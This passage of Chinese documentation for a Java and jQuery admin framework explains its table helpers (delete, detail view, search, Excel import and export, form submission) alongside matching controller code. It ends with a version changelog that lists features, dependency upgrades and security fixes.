 removeAll: function() {
 	table.set();
 	var rows = $.common.isEmpty(table.options.uniqueId) ? $.table.selectFirstColumns() : $.table.selectColumns(table.options.uniqueId);
 	if (rows.length == 0) {
 		$.modal.alertWarning("请至少选择一条记录");
 		return;
 	}
 	$.modal.confirm("确认要删除选中的" + rows.length + "条数据吗?", function() {
 		var url = table.options.removeUrl;
 		var data = { "ids": rows.join() };
 		$.operate.submit(url, "post", "json", data);
 	});
 },

后端代码：

 // 批量删除方法
 @PostMapping("/remove")
 @ResponseBody
 public AjaxResult remove(String ids)
 {
 return toAjax(xxxxService.deleteXxxxByIds(ids));
 }

总结：`removeAll`方法里面默认会找到选择的第一列，其他情况可以设置指定列`uniqueId`即可。
操作`table.options.removeUrl`地址，弹窗`table.options.modalName`标题

调用方式：

 $.operate.removeAll()

## 查看详情

查看记录数据的详情在我们项目研发中也是非常多见的，因此基于使用频率，我们也内置集成了查看详情的功能。

函数主体：

 // 详细信息
 detail: function(id, width, height) {
 	table.set();
 	var _url = $.operate.detailUrl(id);
 	var _width = $.common.isEmpty(width) ? "800" : width;
 	var _height = $.common.isEmpty(height) ? ($(window).height() - 50) : height;
 	//如果是移动端，就使用自适应大小弹窗
 	if ($.common.isMobile()) {
 		_width = 'auto';
 		_height = 'auto';
 	}
 	var options = {
 		title: table.options.modalName + "详细",
 		width: _width,
 		height: _height,
 		url: _url,
 		skin: 'layui-layer-gray',
 		btn: ['关闭'],
 		yes: function (index, layero) {
 			layer.close(index);
 		}
 	};
 	$.modal.openOptions(options);
 },

 // 详细访问地址
 detailUrl: function(id) {
 	var url = "/404.html";
 	if ($.common.isNotEmpty(id)) {
 		url = table.options.detailUrl.replace("{id}", id);
 	} else {
 		var id = $.common.isEmpty(table.options.uniqueId) ? $.table.selectFirstColumns() : $.table.selectColumns(table.options.uniqueId);
 		if (id.length == 0) {
 			$.modal.alertWarning("请至少选择一条记录");
 			return;
 		}
 		url = table.options.detailUrl.replace("{id}", id);
 	}
 	return url;
 },

后端代码：

 // 查询详细方法
 @GetMapping("/detail/{xxId}")
 public String detail(@PathVariable("xxId") Long xxId, ModelMap mmap)
 {
 	mmap.put("xxxx", xxxxService.selectXxxxById(xxId));
 	return prefix + "/detail";
 }

参数说明：

 * `id` 需要传入到后台的唯一标识
 * `width` 弹窗宽度，一个数值(不传时默认弹窗自适应显示)
 * `height` 弹窗高度，一个数值(不传时默认弹窗自适应显示)

总结：`detail`方法里面进行了判断存在ID则进行内容替换，同时可以传入指定宽度高度。
操作`table.options.detailUrl`地址，弹窗`table.options.modalName`标题

调用方式：

 // 传参调用，例如：/system/user/detail/{1} 会被替换为 /system/user/detail/1
 $.operate.detail(1)

 // 设置宽高
 $.operate.detail(1, '770', '380');

## 搜索功能

对于大量的数据列表而言，我们常常需要根据条件获得我们所需要的数据源，这是条件搜索就可以帮助我们实现，正如很多模块我们所看到的那样在数据列表上方有很多的条件筛选框， 这是我们可以选择我们所需要查询的条件，然后去定向搜索，鉴于此框架也做了常规的集成。

函数主体：

 // 搜索-默认第一个form
 search: function(formId, tableId) {
 	table.set(tableId);
 	table.options.formId = $.common.isEmpty(formId) ? $('form').attr('id') : formId;
 	var params = $.common.isEmpty(tableId) ? $("#" + table.options.id).bootstrapTable('getOptions') : $("#" + tableId).bootstrapTable('getOptions');
 	if($.common.isNotEmpty(tableId)){
 		$("#" + tableId).bootstrapTable('refresh', params);
 	} else{
 		$("#" + table.options.id).bootstrapTable('refresh', params);
 	}
 },

后端代码：

 // 查询方法
 @PostMapping("/list")
 @ResponseBody
 public TableDataInfo list(Xxxx xxxx)
 {
 	startPage();
 	List<Xxxx> list = xxxxService.selectXxxxList(xxxx);
 	return getDataTable(list);
 }

参数说明：

 * `formId` 查询表单ID
 * `tableId` 查询表格ID

总结：默认查询第一个表单`form`以及表格`table.options.id`，`search`方法里面也进行了判断`formId`，`tableId`可以传入指定表单ID，表格ID查询。

调用方式：

 // 普通查询调用
 $.table.search()

 // 查询指定表单ID
 $.table.search('formId')

 // 查询查询表单ID，表格ID
 $.table.search('formId', 'tableId')

## 导入功能

对于数据量大，导入可以大大提高使用者的使用效率，鉴于此框架也做了常规的集成。

函数主体：

 // 导入数据
 importExcel: function(formId, width, height) {
 	table.set();
 	var currentId = $.common.isEmpty(formId) ? 'importTpl' : formId;
 	var _width = $.common.isEmpty(width) ? "400" : width;
 	var _height = $.common.isEmpty(height) ? "230" : height;
 	layer.open({
 		type: 1,
 		area: [_width + 'px', _height + 'px'],
 		fix: false,
 		//不固定
 		maxmin: true,
 		shade: 0.3,
 		title: '导入' + table.options.modalName + '数据',
 		content: $('#' + currentId).html(),
 		btn: ['<i class="fa fa-check"></i> 导入', '<i class="fa fa-remove"></i> 取消'],
 		// 弹层外区域关闭
 		shadeClose: true,
 		btn1: function(index, layero){
 			var file = layero.find('#file').val();
 			if (file == '' || (!$.common.endWith(file, '.xls') && !$.common.endWith(file, '.xlsx'))){
 				$.modal.msgWarning("请选择后缀为 “xls”或“xlsx”的文件。");
 				return false;
 			}
 			var index = layer.load(2, {shade: false});
 			$.modal.disable();
 			var formData = new FormData(layero.find('form')[0]);
 			$.ajax({
 				url: table.options.importUrl,
 				data: formData,
 				cache: false,
 				contentType: false,
 				processData: false,
 				type: 'POST',
 				success: function (result) {
 					if (result.code == web_status.SUCCESS) {
 						$.modal.closeAll();
 						$.modal.alertSuccess(result.msg);
 						$.table.refresh();
 					} else if (result.code == web_status.WARNING) {
 						layer.close(index);
 						$.modal.enable();
 						$.modal.alertWarning(result.msg)
 					} else {
 						layer.close(index);
 						$.modal.enable();
 						$.modal.alertError(result.msg);
 					}
 				}
 			});
 		}
 	});
 },

后端代码：

 // 导入方法
 @PostMapping("/importData")
 @ResponseBody
 public AjaxResult importData(MultipartFile file, boolean updateSupport) throws Exception
 {
 	ExcelUtil<Xxxx> util = new ExcelUtil<Xxxx>(Xxxx.class);
 	List<Xxxx> xxxxList = util.importExcel(file.getInputStream());
 	String message = xxxxService.importXxxx(xxxxList, updateSupport);
 	return AjaxResult.success(message);
 }

参数说明：

 * `formId` 显示指定表单ID元素内容
 * `width` 弹窗宽度，一个数值(不传时默认弹窗400显示)
 * `height` 弹窗高度，一个数值(不传时默认弹窗230显示)

总结：`importExcel`方法里面进行了判断不存在`formId`参数则使用默认的`importTpl`，同时在回调函数实现了文件上传的ajax请求。
操作`table.options.importUrl`地址，弹窗`table.options.modalName`标题

调用方式：

 // 普通查询调用
 $.table.importExcel()

 // 显示指定表单ID
 $.table.importExcel('formId')

 // 显示指定表单ID，同时设置宽高
 $.table.importExcel('formId', '770', '380');

## 下载模板

对于一些情况在导入前需要下载自定义模块的情况，也做了常规的集成。

函数主体：

 // 下载模板
 importTemplate: function() {
 	table.set();
 	$.get(table.options.importTemplateUrl, function(result) {
 		if (result.code == web_status.SUCCESS) {
 			window.location.href = ctx + "common/download?fileName=" + encodeURI(result.msg) + "&delete=" + true;
 		} else if (result.code == web_status.WARNING) {
 			$.modal.alertWarning(result.msg)
 		} else {
 			$.modal.alertError(result.msg);
 		}
 	});
 },

后端代码：

 // 下载模板
 @GetMapping("/importTemplate")
 @ResponseBody
 public AjaxResult importTemplate()
 {
 	ExcelUtil<Xxxx> util = new ExcelUtil<Xxxx>(Xxxx.class);
 	return util.importTemplateExcel("xx数据");
 }

总结：`importTemplate`会直接请求后端接口，生成模块成功后进行下载操作。
操作`table.options.importTemplateUrl`地址。

调用方式：

 $.table.importTemplate();

## 导出功能

项目中经常需要使用导入导出功能来加快数据的操作，框架实现的方式是先读取数据后上传到本地，等文件生成后，将文件传送到存储在本地磁盘（也可以改成CDN）进行存储，然后返回上传后的存储地址。 前端需要调用下载请求后再进行处理。对于高耗时的下载请求时，会有一定的优化。

函数主体：

 // 导出数据
 exportExcel: function(formId) {
 	table.set();
 	$.modal.confirm("确定导出所有" + table.options.modalName + "吗？", function() {
 		var currentId = $.common.isEmpty(formId) ? $('form').attr('id') : formId;
 		var params = $("#" + table.options.id).bootstrapTable('getOptions');
 		var dataParam = $("#" + currentId).serializeArray();
 		dataParam.push({ "name": "orderByColumn", "value": params.sortName });
 		dataParam.push({ "name": "isAsc", "value": params.sortOrder });
 		$.modal.loading("正在导出数据，请稍后...");
 		$.post(table.options.exportUrl, dataParam, function(result) {
 			if (result.code == web_status.SUCCESS) {
 				window.location.href = ctx + "common/download?fileName=" + encodeURI(result.msg) + "&delete=" + true;
 			} else if (result.code == web_status.WARNING) {
 				$.modal.alertWarning(result.msg)
 			} else {
 				$.modal.alertError(result.msg);
 			}
 			$.modal.closeLoading();
 		});
 	});
 },

后端代码：

 // 导出数据
 @PostMapping("/export")
 @ResponseBody
 public AjaxResult export(Xxxx xxxx)
 {
 	List<Xxxx> list = xxxxService.selectXxxxList(xxxx);
 	ExcelUtil<Xxxx> util = new ExcelUtil<Xxxx>(Xxxx.class);
 	return util.exportExcel(list, "xx数据");
 }

参数说明：

 * `formId` 显示指定表单ID元素内容

总结：`exportExcel`默认导出参数为第一个表单`form`，同时也可以传入指定`formId`。
操作`table.options.exportUrl`地址，弹窗`table.options.modalName`标题

调用方式：

 // 普通查询调用
 $.table.exportExcel()

 // 导出指定表单参数
 $.table.exportExcel('formId')

## 提交功能

提交功能我们并不陌生，在新增和修改页面中，都会有提交按钮的出现，顾名思义就是提交这条数据到后台处理。

函数主体：

 // 提交数据
 save: function(url, data, callback) {
 	var config = {
 		url: url,
 		type: "post",
 		dataType: "json",
 		data: data,
 		beforeSend: function () {
 			$.modal.loading("正在处理中，请稍后...");
 			$.modal.disable();
 		},
 		success: function(result) {
 			if (typeof callback == "function") {
 				callback(result);
 			}
 			$.operate.successCallback(result);
 		}
 	};
 	$.ajax(config)
 },

后端代码：

 // 新增提交
 @PostMapping("/add")
 @ResponseBody
 public AjaxResult addSave(@Validated Xxxx xxxx)
 {
 	return toAjax(xxxxService.insertXxxx(xxxx));
 }

 // 修改提交
 @PostMapping("/edit")
 @ResponseBody
 public AjaxResult editSave(@Validated Xxxx xxxx)
 {
 	return toAjax(xxxxService.updateXxxx(xxxx));
 }

参数说明：

 * `url` 提交的后台地址
 * `data` 提交到后台的数据
 * `callback` 回调函数，提交成功之后会默认进行回调

调用方式：

 // 普通调用
 $.operate.save(prefix + "/add", $('#form-xxxx').serialize());

 // 提交设置回调函数
 $.operate.save(prefix + "/add", $('#form-xxxx').serialize(), function(result) {
 // 状态码
 	console.log(result.code);
 	// 消息内容
 console.log(result.msg);
 });

---

## 更新日志

## v4.7.4

 * v4.7.4 2022-06-01

 * 用户头像上传图片格式限制
 * Excel注解支持color属性设置字体颜色
 * 设置分页参数默认值
 * 主子表操作列新增单个删除
 * 定时任务检查Bean包名是否为白名单配置
 * 升级spring-boot到最新版本2.5.14
 * 升级shiro到最新版本1.9.0
 * 升级oshi到最新版本6.1.6
 * 升级fastjson到最新版1.2.83 安全修复版本
 * 文件上传兼容Weblogic环境
 * 新增清理分页的线程变量方法
 * 新增获取不带后缀文件名称方法
 * 用户缓存信息添加部门ancestors祖级列表
 * 自定义ShiroFilterFactoryBean防止中文请求被拦截
 * 字典类型必须以字母开头，且只能为（小写字母，数字，下滑线）
 * 优化IP地址获取到多个的问题
 * 优化表格冻结列阴影效果显示
 * 优化菜单侧边栏滚动条尺寸及颜色
 * 优化显示顺序orderNum类型为整型
 * 优化接口使用泛型使其看到响应属性字段
 * 优化导出数据LocalDateTime类型无数据问题
 * 修复导入Excel时字典字段类型为Long转义为空问题
 * 优化导出excel单元格验证,包含变更为开头.防止正常内容被替换
 * 修复URL类型回退键被禁止问题
 * 修复表格客户端分页序号显示错误问题
 * 修复代码生成拖拽多次出现的排序不正确问题
 * 修复表格打印组件不识别多层对象属性值问题
 * 修复操作日志查询类型条件为0时会查到所有数据
 * 修复Excel注解prompt/combo同时使用不生效问题
 * 修复初始化多表格处理回调函数时获取的表格配置不一致问题
 * 其他细节优化

## v4.7.3

 * v4.7.3 2022-03-01

 * 表格树支持分页/异步加载
 * 代码生成预览支持复制内容
 * 定时任务默认保存到内存中执行
 * 代码生成同步保留必填/类型选项
 * 页面若未匹配到字典标签则返回原字典值
 * 用户访问控制时校验数据权限，防止越权
 * 导出Excel时屏蔽公式，防止CSV注入风险
 * 升级spring-boot到最新版本2.5.10
 * 升级spring-boot-mybatis到最新版2.2.2
 * 升级pagehelper到最新版1.4.1
 * 升级oshi到最新版本6.1.2
 * 升级bootstrap-table到最新版本1.19.1
 * 服务监控新增运行参数信息显示
 * 定时任务目标字符串验证包名白名单
 * 文件上传接口新增原/新文件名返回参数
 * 定时任务屏蔽违规的字符
 * 分页数据新增分页参数合理化参数
 * 表格父子视图添加点击事件打开示例
 * 优化上传文件名称命名规则
 * 优化加载字典缓存数据
 * 优化任务队列满时任务拒绝策略
 * 优化IE11上传预览不显示的问题
 * 优化Excel格式化不同类型的日期对象
 * 优化国际化配置多余的zh请求问题
 * 优化新版Chrome浏览器回退出现的遮罩层
 * 修复EMAIL类型回退键被禁止问题
 * 修复Xss注解字段值为空时的异常问题
 * 其他细节优化

## v4.7.2

 * v4.7.2 2021-12-23

 * 自定义xss校验注解实现
 * 进入修改页面方法添加权限标识
 * 代码生成创建按钮添加超级管理员权限
 * 代码生成创建表检查关键字，防止注入风险
 * 修复定时任务多参数逗号分隔的问题
 * 修复表格插件一起使用出现的声明报错问题
 * 修复代码生成主子表模板删除方法缺少事务
 * 升级oshi到最新版本v5.8.6
 * 升级velocity到最新版本2.3
 * 升级fastjson到最新版1.2.79
 * 升级log4j2到最新版2.17.0 防止漏洞风险
 * 升级thymeleaf到最新版3.0.14 阻止远程代码执行漏洞
 * 优化修改/授权角色实时生效
 * 修整tomcat配置参数已过期问题
 * 前端添加单独的二代身份证校验
 * 优化新增部门时验证用户所属部门
 * 优化查询用户的角色组&岗位组代码
 * 请求分页方法设置成通用方便灵活调用
 * 优化日期类型错误提示与图标重叠问题
 * 其他细节优化

## v4.7.1

 * v4.7.1 2021-11-10

 * 新增是否开启页签功能
 * 代码生成的模块增加创建表功能
 * Excel导入支持@Excels注解
 * Excel注解支持导入导出标题信息
 * Excel注解支持自定义数据处理器
 * 日志注解新增是否保存响应参数
 * 防重提交注解支持配置间隔时间/提示消息
 * 网页部分操作禁止使用后退键（Backspace）
 * 实例演示中增加多层窗口获取值
 * 弹出层openOptions增加动画属性
 * 升级spring-boot到最新版本2.5.6
 * 升级spring-boot-mybatis到最新版2.2.0
 * 升级pagehelper到最新版1.4.0
 * 升级oshi到最新版本v5.8.2
 * 升级druid到最新版1.2.8
 * 升级fastjson到最新版1.2.78
 * 升级thymeleaf-extras-shiro到最新版本v2.1.0
 * 升级bootstrap-fileinput到最新版本v5.2.4
 * 修改阿里云maven仓库地址为新版地址
 * 定时任务屏蔽违规字符
 * 增加sendGet无参请求方法
 * 代码生成去掉多余的排序字段
 * 优化启动脚本参数优化
 * 优化页签关闭右侧清除iframe元素
 * 优化多表格切换表单查询参数
 * 优化表格实例切换event不能为空
 * 优化mybatis全局默认的执行器
 * 优化导入Excel数据关闭时清理file
 * 优化Excel导入图片可能出现的异常
 * 优化记录登录信息，防止不必要的修改
 * 优化aop语法，使用spring自动注入注解
 * 修复无法被反转义问题
 * 修复拖拽行数据错位问题
 * 修复新窗口打开页面关闭弹窗报错
 * 修复富文本回退键被禁止&控制台报错问题
 * 修复自定义弹出层全屏参数无效问题
 * 修复树表代码生成短字段无法识别问题
 * 修复apple/webkit浏览器时间无法格式化
 * 修复后端主子表代码模板方法名生成错误问题
 * 修复swagger没有指定dataTypeClass导致启动出现warn日志
 * 其他细节优化

## v4.7.0

 * v4.7.0 2021-09-01

 * 优化弹出层显示在顶层窗口
 * 定时任务支持在线生成cron表达式
 * Excel注解支持Image图片导入
 * 支持配置是否开启记住我功能
 * 修改时检查用户数据权限范围
 * 表单重置开始/结束时间控件
 * 新增多图上传示例
 * 启用父部门状态排除顶级节点
 * 富文本默认dialogsInBody属性
 * 去除默认分页合理化参数
 * 顶部菜单跳转添加绝对路径
 * 升级oshi到最新版本v5.8.0
 * 升级shiro到最新版本v1.8.0
 * 升级commons.io到最新版本v2.11.0
 * 升级jquery到最新版v3.6.0
 * 升级icheck到最新版v1.0.3
 * 升级layer到最新版本v3.5.1
 * 升级layui到最新版本v2.6.8
 * 升级laydate到最新版本v5.3.1
 * 升级select2到最新版v4.0.13
 * 升级cropper到最新版本v1.5.12
 * 升级summernote到最新版本v0.8.18
 * 升级duallistbox到最新版本v3.0.9
 * 升级jquery.validate到最新版本v1.19.3
 * 升级bootstrap-suggest到最新版本v0.1.29
 * 升级bootstrap-select到最新版本v1.13.18
 * 升级bootstrap-fileinput到最新版本v5.2.3
 * 查询表格指定列值增加是否去重属性
 * 删除sourceMappingURL源映射
 * 去除多余的favicon.ico引入
 * 优化代码生成模板
 * 优化XSS跨站脚本过滤
 * 补充定时任务表字段注释
 * 定时任务屏蔽ldap远程调用
 * 定时任务屏蔽http(s)远程调用
 * 定时任务对检查异常进行事务回滚
 * 调度日志详细页添加关闭按钮
 * 优化异常打印输出信息
 * 优化移动端进入首页样式
 * 优化用户操作不能删除自己
 * 默认开始/结束时间绑定控件选择类型
 * 其他细节优化

## v4.6.2

 * v4.6.2 2021-07-01

 * 优化参数&字典缓存操作
 * 新增表格参数（导出方式&导出文件类型）
 * 新增表格示例（自定义视图分页）
 * 新增示例（表格列拖拽）
 * 集成yuicompressor实现(CSS/JS压缩)
 * 新增表格参数（是否支持打印页面showPrint）
 * 支持bat脚本执行应用
 * 修复存在的SQL注入漏洞问题
 * 定时任务屏蔽rmi远程调用
 * 导出Excel文件支持数据流下载方式
 * 实例演示弹层组件增加相册层示例
 * 删除操作日志记录信息
 * 增加表格重置分页的参数
 * 限制超级管理员不允许操作
 * 树级结构更新子节点使用replaceFirst
 * 支持动态生成密匙，防止默认密钥泄露
 * 升级pagehelper到最新版1.3.1
 * 升级oshi到最新版本v5.7.4
 * 升级swagger到最新版本v3.0.0
 * 升级commons.io到最新版本v2.10.0
 * 升级commons.fileupload到最新版本v1.4
 * 升级bootstrap-table到最新版本v1.18.3
 * 升级druid到最新版本v1.2.6
 * 升级fastjson到最新版1.2.76
 * 升级layui到最新版本v2.6.6
 * 升级layer到最新版本v3.5.0
 * 升级laydate到最新版本v5.3.0
 * 优化表格树移动端&边框显示
 * 新增表格刷新options配置方法
 * 优化图片工具类读取文件，防止异常
 * 修复表格图片预览移动端宽高无效问题
 * 主子表通用操作封装处理增加文本域类型
 * 日志注解兼容获取json类型的参数
 * 修复表单向导插件有滚动条时底部工具栏无法固定问题
 * 修复导出角色数据范围翻译缺少仅本人
 * 修正Velocity模板初始字符集
 * 升级mybatis到最新版3.5.6 阻止远程代码执行漏洞
 * 优化代码生成导出模板名称
 * 修改个人中心密码长度提醒
 * 实例演示中弹出表格增加以回调形式回显到父窗体
 * 修复登录页面弹窗文字不显示的问题
 * 其他细节优化

## v4.6.1

 * v4.6.1 2021-04-12

 * 新增IE浏览器版本过低提示页面
 * 新增详细信息tab页签方式
 * 新增解锁屏幕打开上次页签
 * 数据监控默认账户密码防止越权访问
 * 新增表格示例（导出选择列）
 * 个人信息添加手机&邮箱重复验证
 * 个人中心刷新后样式问题
 * 操作日志返回参数添加非空验证
 * velocity剔除commons-collections版本，防止3.2.1版本的反序列化漏洞
 * 子表模板默认日期格式化
 * 代码生成预览语言根据后缀名高亮显示
 * 代码生成主子表相同字段导致数据问题
 * 升级SpringBoot到最新版本2.2.13
 * 升级shiro到最新版1.7.1 阻止身份认证绕过漏洞
 * 升级bootstrapTable到最新版本v1.18.2
 * 升级bootstrapTable相关组件到最新版本v1.18.2
 * 升级fastjson到最新版1.2.75
 * 升级druid到最新版本v1.2.4
 * 升级oshi到最新版本v5.6.0
 * 修改ip字段长度防止ipv6地址长度不够
 * 搜索建议示例选择后隐藏列表
 * 主子表示例增加初始化数据
 * 优化Excel导入增加空行判断
 * 修复横向菜单无法打开页签问题
 * 修复导入数据为负浮点数时，导入结果会丢失精度问题
 * 优化更多操作按钮左侧移入内容闪现消失情况
 * 修复主子表提交中列隐藏后出现列偏移问题
 * 单据打印网页时通过hidden-print隐藏元素
 * 表格销毁清除记住选择数据
 * 增加表格动态列示例
 * 代码生成选择主子表关联元素必填
 * tree根据Id和Name选中指定节点增加空判断
 * 其他细节优化

## v4.6.0

 * v4.6.0 2021-01-01

 * 新增缓存监控管理
 * 新增锁定屏幕功能
 * 菜单新增是否刷新页面
 * 删除用户和角色解绑关联
 * 新增密码强度字符范围提示
 * 防止匿名访问进行过滤
 * 升级SpringBoot到最新版本2.2.12
 * 升级poi到最新版本4.1.2
 * 升级bitwalker到最新版本1.21
 * 升级bootstrap-fileinput到最新版本5.1.3
 * 升级bootstrapTable到最新版本v1.18.0
 * 升级bootstrapTable相关组件到最新版本v1.18.0
 * 升级oshi到最新版本v5.3.6
 * 新增示例（标签 & 提示）
 * 添加单据打印示例
 * 修改表格初始参数sortName默认值为undefined
 * 新增表格参数（自定义打印页面模板printPageBuilder）
 * 新增表格参数（是否显示行间隔色striped）
 * 新增表格参数（渲染完成后执行的事件onPostBody）
 * Excel注解支持Image图片导出
 * Excel支持注解align对齐方式
 * Excel支持导入Boolean型数据
 * 主子表操作添加通用addColumn方法
 * 代码生成日期控件区分范围
 * 代码生成数据库文本类型生成表单文本域
 * 修复生成主子表外键名错误
 * 选项卡新增是否刷新属性
 * 修复树表格表头跟表格宽度不同步的问题
 * 表格树加载完成触发tooltip方法
 * 使用widthUnit定义树表格选项单位
 * 修复主子表editColumn序列问题
 * 修复添加全屏在无参数时没有替换url参数问题
 * 弹出层openOptions移动端自适应
 * 防止错误页返回主页出现嵌套问题
 * 设置回显数据字典验证防止空值
 * 其他细节优化

## v4.5.1

 * v4.5.1 2020-11-18

 * 阻止任意文件下载漏洞
 * 升级shiro到最新版1.7.0 阻止权限绕过漏洞
 * 升级druid到最新版本v1.2.2
 * 新增表格行触发事件（onCheck、onUncheck、onCheckAll、onUncheckAll）
 * 修复多页签关闭非当前选项出现空白问题
 * 代码生成预览支持高亮显示
 * mapperLocations配置支持分隔符
 * 权限信息调整
 * 个人中心头像和上传头像增加默认图片
 * 全局配置类保持和其他应用命名相同

## v4.5.0

 * v4.5.0 2020-10-20

 * 新增菜单导航显示风格（default为左侧导航菜单，topnav为顶部导航菜单）
 * 菜单&数据权限新增（展开/折叠 全选/全不选 父子联动）
 * 账号密码支持自定义更新周期
 * 初始密码支持自定义修改策略
 * 新增校验用户修改新密码不能与旧密码相同
 * 添加检查密码范围支持的特殊字符包括：~!@#$%^&*()-=_+
 * 注册账号设置默认用户名称及密码最后更新时间
 * 去除用户手机邮箱部门必填验证
 * 新增日期格式化方法
 * 代码生成添加bit类型
 * 树结构加载添加callBack回调方法
 * 修复用户管理页面滚动返回顶部条失效
 * 修复代码生成模板文件上传组件缺少ctx的问题
 * 限制系统内置参数不允许删除
 * 新增表格列宽拖动插件
 * 新增Ajax局部刷新demo
 * 新增是否开启页脚功能
 * 新增表格参数（通过自定义函数设置标题样式headerStyle）
 * 新增表格参数（通过自定义函数设置页脚样式footerStyle）
 * 修复窗体大小改变后浮动提示框失效问题
 * 生成代码补充必填样式
 * 生成页面时不忽略remark属性
 * 字典数据列表页添加关闭按钮
 * Excel注解支持自动统计数据总和
 * 升级springboot到2.1.17 提升安全性
 * 升级pagehelper到最新版1.3.0
 * 升级druid到最新版本v1.2.1
 * 升级fastjson到最新版1.2.74
 * 升级bootstrap-fileinput到最新版本5.1.2
 * 升级oshi到最新版本v5.2.5
 * 表单向导插件更换为jquery-smartwizard
 * 修改主子表提交示例代码防止渲染失效
 * 添加导入数据弹出窗体自定义宽高
 * 用户信息参数返回忽略掉密码字段
 * 优化关闭窗体添加index参数
 * 回显数据字典（字符串数组）增加空值判断
 * 修改前端密码长度校验和错误提示不符问题
 * AjaxResult重写put方法，以方便链式调用
 * 增强验证码校验的语义，更易懂
 * 导入excel整形值校验优化
 * Excel导出类型NUMERIC支持精度浮点类型
 * 导出Excel调整targetAttr获取值方法，防止get方法不规范
 * 输入框组验证错误后置图标提示颜色
 * 上传媒体类型添加视频格式
 * 数据权限判断参数类型
 * 修正数据库字符串类型nvarchar
 * 优化递归子节点
 * 修复多表格搜索formId无效
 * 其他细节优化

## v4.4.0

 * v4.4.0 2020-08-24

 * 升级bootstrapTable到最新版本1.17.1
 * 升级shiro到最新版1.6.0 阻止权限绕过漏洞
 * 升级fastjson到最新版1.2.73
 * 代码生成支持同步数据库
 * 代码生成支持富文本控件
 * 用户密码支持自定义配置规则
 * 新增表格自动刷新插件
 * 新增表格打印配置插件
 * 更换图片裁剪工具为cropper
 * Excel支持sort导出排序
 * 代码生成支持自定义路径
 * 代码生成支持选择上级菜单
 * 代码生成支持上传控件
 * 新增表格参数（自定义加载文本的字体大小loadingFontSize）
 * Excel注解支持设置BigDecimal精度&舍入规则
 * 操作日志记录排除敏感属性字段
 * 修复不同浏览器附件下载中文名乱码的问题
 * 用户分配角色不允许选择超级管理员角色
 * 更换表格冻结列插件
 * 添加右侧冻结列示例
 * 升级表格行编辑&移动端适应插件
 * 修复更新表格插件后无法设置实例配置问题
 * 修复更新表格插件后导致的主子表错误
 * 修复页面存在多表格，回调函数res数据不正确问题
 * 强退&过期清理登录帐号缓存会话
 * 表格树标题内容支持html语义化标签
 * 修复配置应用的访问路径首页页签重复问题
 * 优化openTab打开时滚动到当前页签
 * 表格请求方式method支持自定义配置
 * 菜单页签联动优化
 * 用户邮箱长度限制修改为50
 * 主子表示例添加日期格式案例
 * 修改表格行内编辑示例旧值参数
 * 操作日志查询方式调整
 * 唯一限制条件只返回单条数据
 * 修改Excel设置STRING单元格类型
 * 添加获取当前的环境配置方法
 * 截取返回参数长度，防止超出异常
 * 定时任务cron表达式验证
 * 拆分表格插件，按需引入
 * 多行文本框补齐必填错误提示背景
 * 其他细节优化

## v4.3.1

 * v4.3.1 2020-07-05

 * 国家信息安全漏洞（请务必保持cipherKey密钥唯一性）
 * 升级shiro到最新版1.5.3 阻止权限绕过漏洞
 * 修改验证码在使用后清除，防止多次使用
 * 检查字符支持小数点&降级改成异常提醒
 * openOptions函数中加入自定义maxmin属性
 * 支持openOptions方法最大化
 * 支持openOptions方法多个按钮回调
 * 新增isLinkage支持页签与菜单联动
 * 修改代码生成导入表结构出现异常页面不提醒问题
 * 优化用户头像发生错误，则显示一个默认头像
 * Excel导出支持字典类型

## v4.3.0

 * v4.3.0 2020-06-22

 * 代码生成模板支持主子表
 * 代码生成显示类型支持复选框
 * 前端表单样式修改成圆角
 * 新增回显数据字典（字符串数组）
 * 修复浏览器手动缩放比例后菜单无法自适应问题
 * 限制用户不允许选择系统管理员角色
 * 用户信息添加输入框组图标&鼠标按下显示密码
 * 升级fastjson到最新版1.2.70 修复高危安全漏洞
 * 升级Bootstrap版本到v3.3.7
 * 修复selectColumns方法获取子对象数据无效问题
 * 修改数据源类型优先级，先根据方法，再根据类
 * 修改上级部门（选择项排除本身和下级）
 * 首页菜单显示调整
 * 添加是否开启swagger配置
 * 新增示例（主子表提交）
 * 新增示例（多级联动下拉示例）
 * 新增示例（表格属性data数据加载）
 * 新增表格列参数（是否列选项可见ignore）
 * 新增表格参数（是否启用显示卡片视图cardView）
 * 新增表格参数（是否显示全屏按钮showFullscreen）
 * 新增表格参数（是否启用分页条无限循环的功能paginationLoop）
 * 新增表格参数（是否显示表头showHeader）
 * 表格添加显示/隐藏所有列方法 showAllColumns/hideAllColumns
 * 修复部分情况节点不展开问题
 * 修复关闭标签页后刷新还是上次地址问题
 * 修复选择菜单后刷新页面，菜单箭头显示不对问题
 * 修复jquery表单序列化时复选框未选中不会序列化到对象中问题
 * Excel支持readConverterExp读取字符串组内容
 * 更换IP地址查询接口
 * 默认关闭获取ip地址
 * 操作处理ajaxSuccess判断修正
 * HttpUtils.sendPost()方法，参数无需拼接参数到url
 * 通用http发送方法增加参数 contentType 编码类型
 * HTML过滤器不替换&实体
 * 代码生成浮点型改用BigDecimal
 * 修复表单构建单选和多选框渲染问题
 * 代码生成模板调整，字段为String并且必填则加空串条件
 * 字典数据查询列表根据dictSort升序排序
 * 修复树表对imageView和tooltip方法无效问题
 * 修复Long类型比较相等问题调整
 * 示例demo页面清除html链接，防止点击后跳转出现404
 * 在线用户强退方法合并
 * 添加校验部门包含未停用的子部门
 * 取消回车自动提交表单
 * 'A','I','BUTTON' 标签忽略clickToSelect事件，防止点击操作按钮时选中
 * 邮箱显示截取部分字符串，防止低分辨率错位
 * 代码生成列属性根据sort排序
 * 修复更多操作部分浏览器不兼容情况
 * 图片预览事件属性修正
 * 修复冻结列排序样式无效问题
 * 修复context-path的情况下个人中心刷新导致样式问题
 * 全屏editFull打开适配表树
 * 其他细节优化

## v4.2.0

 * v4.2.0 2020-03-23

 * 用户管理添加分配角色页面
 * 定时任务添加调度日志按钮
 * 新增是否开启用户注册功能
 * 新增页面滚动显示返回顶部按钮
 * 用户&角色&任务添加更多操作按钮
 * iframe框架页会话过期弹出超时提示
 * 移动端登录不显示左侧菜单
 * 侧边栏添加一套深蓝色主题
 * 首页logo固定，不随菜单滚动
 * 支持mode配置history（表示去掉地址栏的#）
 * 任务分组字典翻译（调度日志详细）
 * 字典管理添加缓存读取
 * 字典数据列表标签显示样式
 * 参数管理支持缓存操作
 * 日期控件清空结束时间设置开始默认值为2099-12-31
 * 表格树添加获取数据后响应回调处理
 * 批量替换表前缀调整
 * 支持表格导入模板的弹窗表单加入其它输入控件
 * 表单重置刷新表格树
 * 新增支持导出数据字段排序
 * 新增表格参数（是否单选checkbox）
 * druid未授权不允许访问
 * 表格树父节点兼容0,'0','',null
 * 表单必填的项添加星号
